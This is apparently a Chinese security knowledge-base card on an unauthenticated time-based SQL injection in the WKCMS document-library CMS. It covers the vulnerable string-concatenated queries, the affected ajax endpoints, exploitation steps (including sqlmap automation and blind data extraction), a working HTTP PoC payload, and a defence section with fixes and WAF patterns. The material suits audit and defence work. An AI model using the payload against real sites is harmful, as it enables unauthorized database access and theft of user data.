---
id: web-generic-sqli-wkcms-name-exists-ajax-frontend-concat
title: WKCMS 文库系统 name_exists/email_exists 字符串拼接：前台 ajax 账号校验与注册封禁处 time-based SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: php-cms-model-where-concat-frontend-sqli
aliases:
- WKCMS SQL注入
- 七只熊文库系统 SQL 注入
- name_exists 注入
- ajax_validform_name SQL 注入
- 文库系统 延时盲注
tags:
- php
- cms
- sqli
- blind-sqli
- time-based
- code-audit
- wkcms
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V836
  verified_at: '2026-11-16T00:23:25+08:00'
  notes: 已对照原文与 18 张图片核对：name_exists/email_exists 的 where 字符串拼接、ajax_validform_name 入口与 id=1&param=juju') and sleep(5)# 延时 5.067s 截图一致；将代码示例中控制器方法名由 POST 修正为原文的 _POST；原文未拖数据，time-based 级别未在本地复现
---

## 一句话结论

WKCMS（七只熊文库系统）的 `user` 模型把 `name_exists($name,$id)`/`email_exists($email,$id)` 的入参直接拼进 `where("username='".$name."' AND uid<>'".$id."'")`，而前台 ajax 校验接口只对输入做 `trim` 就传入；攻击者用 `id=1&param=juju') and sleep(5)#` 请求 `/index.php?m=common&a=ajax_validform_name` 即可触发 5 秒延时，构成前台未授权 time-based SQL 注入，可盲注拖取用户与业务数据。

## 原理

- **sink**：`name_exists` 内部构造 `$where = "username='" . $name . "' AND uid<>'" . $id . "'"`，`email_exists` 同理拼接 `email`；随后 `$this->where($where)->count('uid')` 直接执行。`$name`/`$email` 未经过 `addslashes`、`mysql_real_escape_string` 或参数绑定，单引号可直接闭合字符串。
- **source 到 sink**：控制器 `ajax_validform_name()` 取 `$this->_POST('param','trim')` 与 `$this->_POST('id','intval')` 后调用 `D('user')->name_exists($name,$id)`；`trim` 只去空白，不转义引号。`ajax_check_name()`/`ajax_check_email()`/`ajax_check_title()` 用 `_get('username'/'email'/'title','trim')`，同样直通 `name_exists`/`email_exists`/`title_exists`。
- **其他入口**：前台内容控制器 `$id=$this->_request('id','trim')` 被用于 `where("id>".$id)`、`where("id<".$id)` 的上一篇/下一篇查询；注册逻辑的 IP 封禁查询把 `$username`/`$email`（POST trim）拼进 `where("(type='name' AND name='".$username."') OR ...")`。同类拼接在前台共发现 5~7 处。
- **为什么能盲注**：接口只回显 `{"info":"...","status":"y/n"}`，报错被吞/无回显，但 MySQL 的 `sleep(5)` 在拼接后的 WHERE 中执行，HTTP 响应时间可稳定观测；也可用 `and (select ...)` 布尔条件构造盲注。
- **边界**：`$id` 经过 `intval`，注入点在 `$name`/`$email` 等字符串参数；`trim` 不影响引号。

## 触发条件

- 目标为 WKCMS/七只熊文库系统（PHP + ThinkPHP 风格 `D()`/`where()`），前台 ajax 校验接口未登录可访问。
- 后端 MySQL，数据库用户有 `sleep` 等函数权限（默认有）。
- 输入未经过全局 WAF/转义；`param`、`username`、`email` 等参数能到达 `name_exists`/`email_exists`。
- 应用未对 `where` 字符串做二次过滤。

## 利用步骤

1. 访问前台任意页面，确认站点为 WKCMS（七只熊文库系统），并定位 ajax 校验接口：`/index.php?m=common&a=ajax_validform_name`、`a=ajax_check_name`、`a=ajax_check_email`、`a=ajax_check_title`。
2. 先发正常请求记录响应时间，再发注入请求对比延时：
   `POST id=1&param=juju') and sleep(5)#`（表单编码）。
3. 观测 HTTP 响应约 5 秒后返回 `{"info":"","status":"y"}`，确认 time-based 注入成立。
4. 用布尔/时间盲注逐字符取库名、表名、用户表或业务数据；也可交给 sqlmap 以 `--data "id=1&param=..."` 或 `-p param` 自动化。
5. 若前台入口受限，尝试同模型的 `ajax_check_email`（GET email）、内容 `id` 上一篇/下一篇查询、注册封禁查询等其它拼接点。

## PoC

```http
POST /index.php?m=common&a=ajax_validform_name HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 31

id=1&param=juju') and sleep(5)#
```

原文实测：响应约 5 秒后返回 `{"info":"","status":"y"}`（200 OK），正常请求无延时。对应代码：

```php
// user 模型
public function name_exists($name, $id = 0) {
    $where = "username='" . $name . "' AND uid<>'" . $id . "'";
    $result = $this->where($where)->count('uid');
    return $result ? true : false;
}
// 控制器
public function ajax_validform_name() {
    $name = $this->_POST('param', 'trim');
    $id   = $this->_POST('id', 'intval');
    if (D('user')->name_exists($name, $id)) { ... }
}
```

原文未给出数据提取结果，PoC 为时间盲注可复现级别；未在本机复跑。

## 变体与关联

- 变体：`ajax_check_name`/`ajax_check_email`/`ajax_check_title` 通过 GET 传入同样的字符串参数，sink 分别为 `name_exists`/`email_exists`/`title_exists`。
- 变体：前台内容 `where("id>".$id)`/`where("id<".$id)` 与注册封禁的 username/email 拼接，属同一「模型/控制器字符串拼接」缺陷的不同入口。
- 关联：[[web-generic-sqli-xhcms-multi-point-updatexml-error-injection]]（另一 PHP CMS 的多处拼接注入）；[[web-generic-sqli-weiphp5-material-title-like-concat]]（控制器 title 未过滤拼进 LIKE 的同型审计点）。
- 说明：文章还提到上传、路径穿越与 RCE，但未给出细节与 PoC，不在本卡范围。

## 检测与防御

- 代码审计：搜索 `where("...'".$var."'...")`、`name_exists`/`email_exists`/`title_exists` 等模型方法；凡把请求参数拼进 where 字符串的都列为注入点，`trim`/`intval` 不等于转义。
- 修复：改用数组条件或参数绑定（`where(['username'=>$name])`、`where('username = ?', [$name])`）；字符串参数统一 `addslashes`/PDO 预处理。
- 防御：前台 ajax 校验接口限流与登录校验；WAF 拦截 `sleep(`、`and (`、单引号闭合等特征；数据库最小权限。
- 验证：对每个 ajax 接口发送带单引号与 `sleep(2)` 的请求，比较响应时间并断言无差异。
